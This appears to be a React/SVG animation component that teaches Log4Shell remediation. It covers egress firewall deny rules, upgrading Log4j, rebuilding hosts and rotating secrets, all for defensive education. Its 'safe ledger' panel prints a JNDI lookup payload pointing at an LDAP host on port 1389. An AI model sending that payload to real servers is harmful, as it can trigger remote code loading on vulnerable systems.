'use client';

import { useCallback } from 'react';
import gsap from 'gsap';
import { AnimeClipStage, type ClipTimelineApi } from '../../AnimeClipStage';
import { FilmBackdrop } from '../../FilmBackdrop';
import { clipPace } from '../../clipPace';

const FONT = 'ui-monospace, monospace';

const BEATS = [
  {
    id: 0,
    tag: '01',
    title: 'Facility engineers slam a solid emerald hydraulic airlock valve across the street tube',
    story: 'Even before every press finishes upgrading, perimeter guards drop a heavy emerald bulkhead straight across the outbound street vacuum tube—stopping crimson canisters cold.',
    technical: 'Default-deny outbound firewall rules block TCP/389, 636, 1389, and 1099 egress from all DMZ Java application subnets.',
  },
  {
    id: 1,
    tag: '02',
    title: 'A glowing emerald literal-ink shield bolts permanently onto the copper printing press',
    story: 'Engineers bolt a solid emerald literal-ink plate across the copper press chamber so bracketed envelope labels are printed strictly as flat harmless ink forever.',
    technical: 'Upgrade all workloads to Apache Log4j 2.17.1+ (or 2.23+ LTS), removing message pattern lookup evaluation permanently.',
  },
  {
    id: 2,
    tag: '03',
    title: 'Crafted parcels print harmlessly onto the ledger while zero canisters escape',
    story: 'Incoming parcels carrying disguised return notes roll safely through the hardened press into clean logbook ink without ever touching the sealed street tube.',
    technical: 'CISA ED 22-02 defense-in-depth layers patched log4j-core with zero-trust server egress filtering.',
  },
  {
    id: 3,
    tag: '04',
    title: 'Compromised stations are re-imaged cleanly and all exposed staff keys are rotated',
    story: 'Any mailroom station where the workshop wrench alarm rang is rebuilt from a clean blueprint and issued brand-new credentials.',
    technical: 'Re-image affected VMs/containers, rotate DB/cloud/API secrets, and enforce CI/CD SBOM gates against legacy log4j-core.',
  },
];

const CAMERAS = [
  { id: 'WIDE', transform: 'scale(1)' },
  { id: 'AIRLOCK', transform: 'scale(1.26) translate(-12px, -36px)' },
  { id: 'PRESS 2.17+', transform: 'scale(1.26) translate(96px, -14px)' },
  { id: 'REBUILD', transform: 'scale(1.24) translate(-112px, -14px)' },
];

export function Log4jStep4AirlockClip() {
  const build = useCallback(({ root, setBeat }: ClipTimelineApi) => {
    const q = (sel: string) => root.querySelectorAll(sel);
    const tl = gsap.timeline();

    tl.set(q('.l4s4-valve-gate'), { y: -88 });
    tl.set(q('.l4s4-blocked-can'), { x: -110, opacity: 0.9 });
    tl.set(q('.l4s4-deny-badge'), { scale: 0.75, opacity: 0, transformOrigin: 'center center' });
    tl.set(q('.l4s4-ink-shield'), { y: -46, opacity: 0 });
    tl.set(q('.l4s4-safe-ink'), { opacity: 0.2, y: 8 });
    tl.set(q('.l4s4-rebuild-card'), { opacity: 0.25 });
    tl.set(q('.l4s4-check-row'), { x: -16, opacity: 0 });
    tl.set(q('.l4s4-bar'), { y: 14, opacity: 0.22 });

    // Beat 0: Solid emerald hydraulic airlock gate slams down across the street vacuum tube
    tl.addLabel('b0').call(() => setBeat(0), [], 'b0');
    tl.to(q('.l4s4-valve-gate'), { y: 0, duration: 0.65, ease: 'bounce.out' }, 'b0');
    tl.to(q('.l4s4-blocked-can'), { x: 0, duration: 0.7, ease: 'power3.out' }, 'b0+=0.15');
    tl.to(q('.l4s4-blocked-can'), { x: -14, duration: 0.22, ease: 'power2.out' }, 'b0+=0.85');
    tl.to(q('.l4s4-deny-badge'), { scale: 1, opacity: 1, duration: clipPace.teach, ease: 'back.out(1.6)' }, 'b0+=0.45');
    tl.to({}, { duration: clipPace.hold });

    // Beat 1: Glowing emerald literal-ink shield bolts onto the copper press
    tl.addLabel('b1').call(() => setBeat(1), [], 'b1');
    tl.to(q('.l4s4-ink-shield'), { y: 0, opacity: 1, duration: clipPace.travel, ease: 'back.out(1.3)' }, 'b1');
    tl.to({}, { duration: clipPace.hold });

    // Beat 2: Press prints literal ink safely into ledger
    tl.addLabel('b2').call(() => setBeat(2), [], 'b2');
    tl.to(q('.l4s4-safe-ink'), { opacity: 1, y: 0, duration: clipPace.teach, ease: 'power2.out' }, 'b2');
    tl.to({}, { duration: clipPace.hold });

    // Beat 3: Clean rebuild & credential rotation verification checklist
    tl.addLabel('b3').call(() => setBeat(3), [], 'b3');
    tl.to(q('.l4s4-rebuild-card'), { opacity: 1, duration: 0.4, ease: 'power2.out' }, 'b3');
    tl.to(q('.l4s4-check-row'), { x: 0, opacity: 1, stagger: 0.16, duration: clipPace.teach, ease: 'power2.out' }, 'b3+=0.14');
    tl.to(q('.l4s4-bar'), { y: 0, opacity: 1, duration: clipPace.teach, ease: 'power2.out' }, 'b3+=0.3');
    tl.to({}, { duration: clipPace.end });
    return tl;
  }, []);

  return (
    <AnimeClipStage
      testId="technical-clip-log4j-step4"
      stageLabel="STEP #4"
      mitreId="T1190"
      beats={BEATS}
      cameras={CAMERAS}
      build={build}
    >
      <svg
        viewBox="0 0 1200 640"
        className="block h-full w-full"
        role="img"
        aria-label="Emerald hydraulic airlock valve slamming across the street vacuum tube while a glowing emerald Log4j 2.17.1+ literal-ink shield bolts onto the copper press alongside CISA ED 22-02 rebuild and secret rotation checks"
      >
        <defs>
          <linearGradient id="l4s4-bg" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#121e21" />
            <stop offset="100%" stopColor="#091119" />
          </linearGradient>
          <linearGradient id="l4s4-copper" x1="0" y1="0" x2="1" y2="1">
            <stop offset="0%" stopColor="#e59a66" />
            <stop offset="50%" stopColor="#b85c2d" />
            <stop offset="100%" stopColor="#692b12" />
          </linearGradient>
          <linearGradient id="l4s4-emerald" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#34d399" />
            <stop offset="50%" stopColor="#059669" />
            <stop offset="100%" stopColor="#064e3b" />
          </linearGradient>
          <linearGradient id="l4s4-tube" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#bae6fd" stopOpacity="0.38" />
            <stop offset="50%" stopColor="#38bdf8" stopOpacity="0.12" />
            <stop offset="100%" stopColor="#e0f2fe" stopOpacity="0.3" />
          </linearGradient>
        </defs>

        <FilmBackdrop prefix="l4s4" />

        {/* Architectural Hardened Mailroom Frame */}
        <rect x="26" y="48" width="1148" height="436" rx="14" fill="url(#l4s4-bg)" stroke="#10b981" strokeWidth="1.6" strokeOpacity="0.65" />
        <line x1="28" y1="428" x2="1172" y2="428" stroke="#10b981" strokeWidth="2" strokeOpacity="0.4" />

        {/* Top Scene Header */}
        <text x="28" y="30" fill="#e2e8f0" fontSize="12" fontWeight="700" fontFamily={FONT} letterSpacing="0.1em">
          LOG4SHELL · STEP #4 · EMERALD EGRESS AIRLOCK VALVE &amp; LOG4J 2.17.1+ LITERAL-INK SHIELD
        </text>
        <text x="1172" y="30" textAnchor="end" fill="#6ee7b7" fontSize="11.5" fontFamily={FONT}>
          CISA ED 22-02 · HARDENED POSTURE
        </text>

        {/* Overhead Glass Street Vacuum Tube ending cleanly at exterior bulkhead flange */}
        <path d="M196 176 L196 150 Q196 126 222 126 L742 126" fill="none" stroke="url(#l4s4-tube)" strokeWidth="28" strokeLinecap="round" />
        <line x1="222" y1="112" x2="742" y2="112" stroke="#7dd3fc" strokeWidth="2" />
        <line x1="222" y1="140" x2="742" y2="140" stroke="#38bdf8" strokeWidth="2" />
        <rect x="736" y="104" width="14" height="44" rx="4" fill="#475569" stroke="#94a3b8" strokeWidth="1.6" />

        {/* Blocked Crimson Canister Halted Before Airlock */}
        <g transform="translate(466, 115)">
          <g className="l4s4-blocked-can">
            <rect x="0" y="0" width="60" height="22" rx="11" fill="#e11d48" stroke="#fecdd3" strokeWidth="1.8" />
            <text x="30" y="14.5" textAnchor="middle" fill="#fff1f2" fontSize="8.4" fontWeight="700" fontFamily={FONT}>
              1389
            </text>
          </g>
        </g>

        {/* Center-Top: Hydraulic Emerald Airlock Bulkhead Valve */}
        <g transform="translate(534, 62)">
          {/* Heavy Hydraulic Housing Frame */}
          <rect x="0" y="0" width="128" height="44" rx="8" fill="#1e293b" stroke="#34d399" strokeWidth="2" />
          <text x="64" y="20" textAnchor="middle" fill="#a7f3d0" fontSize="9.6" fontWeight="700" fontFamily={FONT}>
            HYDRAULIC AIRLOCK
          </text>
          <text x="64" y="34" textAnchor="middle" fill="#7dd3fc" fontSize="8.4" fontFamily={FONT}>
            EGRESS FIREWALL
          </text>
          {/* Animated Solid Emerald Airlock Slab Slamming Across Tube */}
          <g transform="translate(22, 42)">
            <g className="l4s4-valve-gate">
              <rect x="0" y="0" width="84" height="82" rx="6" fill="url(#l4s4-emerald)" stroke="#a7f3d0" strokeWidth="2.6" />
              <line x1="12" y1="18" x2="72" y2="18" stroke="#064e3b" strokeWidth="4" />
              <line x1="12" y1="64" x2="72" y2="64" stroke="#064e3b" strokeWidth="4" />
              <text x="42" y="45" textAnchor="middle" fill="#ecfdf5" fontSize="10.2" fontWeight="700" fontFamily={FONT}>
                SEALED
              </text>
            </g>
          </g>
          {/* Steel Guide Rails */}
          <rect x="12" y="44" width="10" height="88" fill="#475569" />
          <rect x="106" y="44" width="10" height="88" fill="#475569" />
        </g>

        {/* Egress Deny Telemetry Card */}
        <g transform="translate(462, 224)">
          <g className="l4s4-deny-badge">
            <rect x="0" y="0" width="276" height="174" rx="12" fill="#082f49" stroke="#38bdf8" strokeWidth="2.2" />
            <rect x="14" y="14" width="248" height="32" rx="6" fill="#064e3b" stroke="#34d399" strokeWidth="1.4" />
            <text x="138" y="34" textAnchor="middle" fill="#d1fae5" fontSize="10.4" fontWeight="700" fontFamily={FONT}>
              OUTBOUND AIRLOCK ENFORCED
            </text>
            <text x="20" y="70" fill="#fecdd3" fontSize="10" fontWeight="700" fontFamily={FONT}>
              DENY TCP/389   (LDAP)
            </text>
            <text x="20" y="94" fill="#fecdd3" fontSize="10" fontWeight="700" fontFamily={FONT}>
              DENY TCP/636   (LDAPS)
            </text>
            <text x="20" y="118" fill="#fecdd3" fontSize="10" fontWeight="700" fontFamily={FONT}>
              DENY TCP/1389  (ALT LDAP)
            </text>
            <text x="20" y="142" fill="#fecdd3" fontSize="10" fontWeight="700" fontFamily={FONT}>
              DENY TCP/1099  (JAVA RMI)
            </text>
            <text x="138" y="164" textAnchor="middle" fill="#7dd3fc" fontSize="8.8" fontFamily={FONT}>
              Zero-trust DMZ app-tier outbound policy
            </text>
          </g>
        </g>

        {/* Left: Copper Press Fitted with Glowing Emerald Literal-Ink Shield */}
        <g transform="translate(56, 176)">
          <rect x="0" y="0" width="370" height="266" rx="14" fill="url(#l4s4-copper)" stroke="#fdba74" strokeWidth="2.4" />
          <rect x="16" y="14" width="338" height="38" rx="6" fill="#281107" stroke="#f59e0b" strokeWidth="1.4" />
          <text x="185" y="31" textAnchor="middle" fill="#fde68a" fontSize="10.8" fontWeight="700" fontFamily={FONT}>
            APP-JVM-01 · HARDENED COPPER PRESS
          </text>
          <text x="185" y="46" textAnchor="middle" fill="#86efac" fontSize="9.2" fontFamily={FONT}>
            log4j-core-2.17.1+ (2.23+ LTS)
          </text>

          {/* Recessed Legacy Gear Chamber visible before the emerald shield bolts over it */}
          <rect x="22" y="64" width="326" height="114" rx="10" fill="#0b1120" stroke="#78350f" strokeWidth="2" />
          <circle cx="106" cy="121" r="30" fill="none" stroke="#d97706" strokeWidth="8" strokeDasharray="10 7" opacity="0.65" />
          <circle cx="184" cy="121" r="26" fill="none" stroke="#f43f5e" strokeWidth="8" strokeDasharray="9 6" opacity="0.65" />
          <circle cx="262" cy="121" r="28" fill="none" stroke="#d97706" strokeWidth="8" strokeDasharray="10 7" opacity="0.65" />
          <text x="185" y="168" textAnchor="middle" fill="#94a3b8" fontSize="8.6" fontFamily={FONT}>
            LEGACY LOOKUP GEARS (PENDING 2.17.1+ SHIELD)
          </text>

          {/* Animated Glowing Emerald Literal-Ink Shield Bolted Over Gear Chamber */}
          <g transform="translate(22, 64)">
            <g className="l4s4-ink-shield">
              <rect x="0" y="0" width="326" height="114" rx="10" fill="url(#l4s4-emerald)" stroke="#a7f3d0" strokeWidth="2.8" />
              {/* Four Corner Brass Bolts */}
              <circle cx="14" cy="14" r="5" fill="#fde68a" stroke="#064e3b" strokeWidth="1.4" />
              <circle cx="312" cy="14" r="5" fill="#fde68a" stroke="#064e3b" strokeWidth="1.4" />
              <circle cx="14" cy="100" r="5" fill="#fde68a" stroke="#064e3b" strokeWidth="1.4" />
              <circle cx="312" cy="100" r="5" fill="#fde68a" stroke="#064e3b" strokeWidth="1.4" />
              <text x="163" y="38" textAnchor="middle" fill="#ecfdf5" fontSize="12.5" fontWeight="700" fontFamily={FONT}>
                LITERAL-INK SHIELD BOLTED
              </text>
              <text x="163" y="64" textAnchor="middle" fill="#fef08a" fontSize="10" fontWeight="700" fontFamily={FONT}>
                Message Pattern Lookups Removed
              </text>
              <text x="163" y="88" textAnchor="middle" fill="#d1fae5" fontSize="9.4" fontFamily={FONT}>
                JNDI Disabled by Default · Plain Text Only
              </text>
            </g>
          </g>

          {/* Safe Printed Ledger Output */}
          <g transform="translate(28, 190)">
            <g className="l4s4-safe-ink">
              <rect x="0" y="0" width="314" height="58" rx="6" fill="#fffbeb" stroke="#10b981" strokeWidth="2" />
              <text x="14" y="21" fill="#065f46" fontSize="9.2" fontWeight="700" fontFamily={FONT}>
                LEDGER INK OUTPUT (INERT STRING):
              </text>
              <text x="14" y="42" fill="#334155" fontSize="9.2" fontWeight="700" fontFamily={FONT}>
                {'"${jndi:ldap://198.51.100.42:1389/a}"'}
              </text>
            </g>
          </g>
        </g>

        {/* Right: Clean Rebuilt Station & Credential Rotation Checklist */}
        <g transform="translate(772, 92)">
          <g className="l4s4-rebuild-card">
            <rect x="0" y="0" width="378" height="352" rx="14" fill="#071915" stroke="#10b981" strokeWidth="2.2" />
            <rect x="16" y="14" width="346" height="38" rx="6" fill="#065f46" stroke="#6ee7b7" strokeWidth="1.4" />
            <text x="189" y="31" textAnchor="middle" fill="#ecfdf5" fontSize="11" fontWeight="700" fontFamily={FONT}>
              CISA ED 22-02 · REBUILD &amp; HYGIENE
            </text>
            <text x="189" y="46" textAnchor="middle" fill="#a7f3d0" fontSize="9" fontFamily={FONT}>
              Mandatory whenever java → sh alarm rang
            </text>

            <g transform="translate(20, 70)">
              <g className="l4s4-check-row">
                <rect x="0" y="0" width="338" height="60" rx="8" fill="#0f2922" stroke="#34d399" strokeWidth="1.6" />
                <text x="16" y="24" fill="#6ee7b7" fontSize="10.2" fontWeight="700" fontFamily={FONT}>
                  [OK] RE-IMAGE COMPROMISED HOST
                </text>
                <text x="16" y="44" fill="#cbd5e1" fontSize="9.2" fontFamily={FONT}>
                  Rebuild APP-JVM-01 from clean immutable image
                </text>
              </g>
            </g>

            <g transform="translate(20, 144)">
              <g className="l4s4-check-row">
                <rect x="0" y="0" width="338" height="60" rx="8" fill="#0f2922" stroke="#f59e0b" strokeWidth="1.6" />
                <text x="16" y="24" fill="#fde68a" fontSize="10.2" fontWeight="700" fontFamily={FONT}>
                  [OK] ROTATE EXPOSED STAFF BADGES
                </text>
                <text x="16" y="44" fill="#cbd5e1" fontSize="9.2" fontFamily={FONT}>
                  Rotate DB passwords, cloud IAM &amp; API tokens
                </text>
              </g>
            </g>

            <g transform="translate(20, 218)">
              <g className="l4s4-check-row">
                <rect x="0" y="0" width="338" height="60" rx="8" fill="#0f2922" stroke="#38bdf8" strokeWidth="1.6" />
                <text x="16" y="24" fill="#7dd3fc" fontSize="10.2" fontWeight="700" fontFamily={FONT}>
                  [OK] CONTINUOUS CI/CD SBOM GATE
                </text>
                <text x="16" y="44" fill="#cbd5e1" fontSize="9.2" fontFamily={FONT}>
                  Block any shaded log4j-core &lt; 2.17.1 in builds
                </text>
              </g>
            </g>

            <text x="189" y="316" textAnchor="middle" fill="#86efac" fontSize="10" fontWeight="700" fontFamily={FONT}>
              ZERO OUTBOUND LOOKUPS · ZERO LEGACY JARS
            </text>
          </g>
        </g>

        {/* Bottom Remediation Summary Bar */}
        <g transform="translate(56, 504)">
          <g className="l4s4-bar">
            <rect x="0" y="0" width="1088" height="96" rx="12" fill="#052e16" stroke="#22c55e" strokeWidth="2.2" />
            <rect x="18" y="18" width="186" height="60" rx="8" fill="#166534" stroke="#86efac" strokeWidth="1.6" />
            <text x="111" y="44" textAnchor="middle" fill="#f0fdf4" fontSize="12" fontWeight="700" fontFamily={FONT}>
              PERMANENT FIX
            </text>
            <text x="111" y="64" textAnchor="middle" fill="#fde68a" fontSize="10" fontFamily={FONT}>
              CISA ED 22-02
            </text>
            <text x="224" y="42" fill="#f0fdf4" fontSize="13" fontWeight="700" fontFamily={FONT}>
              DEFENSE-IN-DEPTH: Upgrade to Log4j 2.17.1+ &amp; enforce outbound firewall blocking 389/636/1389/1099
            </text>
            <text x="224" y="68" fill="#fde68a" fontSize="11.2" fontFamily={FONT}>
              Confirm clean rebuilds, secret rotation, and continuous SBOM verification across every container &amp; JAR
            </text>
          </g>
        </g>
      </svg>
    </AnimeClipStage>
  );
}
